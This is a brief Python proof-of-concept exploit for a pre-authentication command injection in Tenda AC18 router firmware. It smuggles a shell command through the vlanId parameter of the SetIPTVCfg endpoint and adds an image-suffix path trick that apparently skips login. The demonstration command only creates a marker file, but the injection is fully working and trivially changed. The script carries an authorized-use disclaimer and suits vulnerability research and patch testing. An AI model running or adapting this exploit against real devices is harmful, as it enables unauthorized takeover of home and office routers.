#!/usr/bin/env python3
"""Tenda AC18 V15.03.05.19(6318) - pre-auth command injection via SetIPTVCfg.

Only use against a device you own or are authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
payload = '";touch /tmp/ac18-iptv;"'
q = urllib.parse.urlencode({"stbEn": "1", "list": "abc", "vlanId": payload, "iptvType": "1"})
with urllib.request.urlopen(f"{BASE}/goform/SetIPTVCfg/x.jpg?{q}", timeout=10) as r:
    print(r.status, r.read(120))
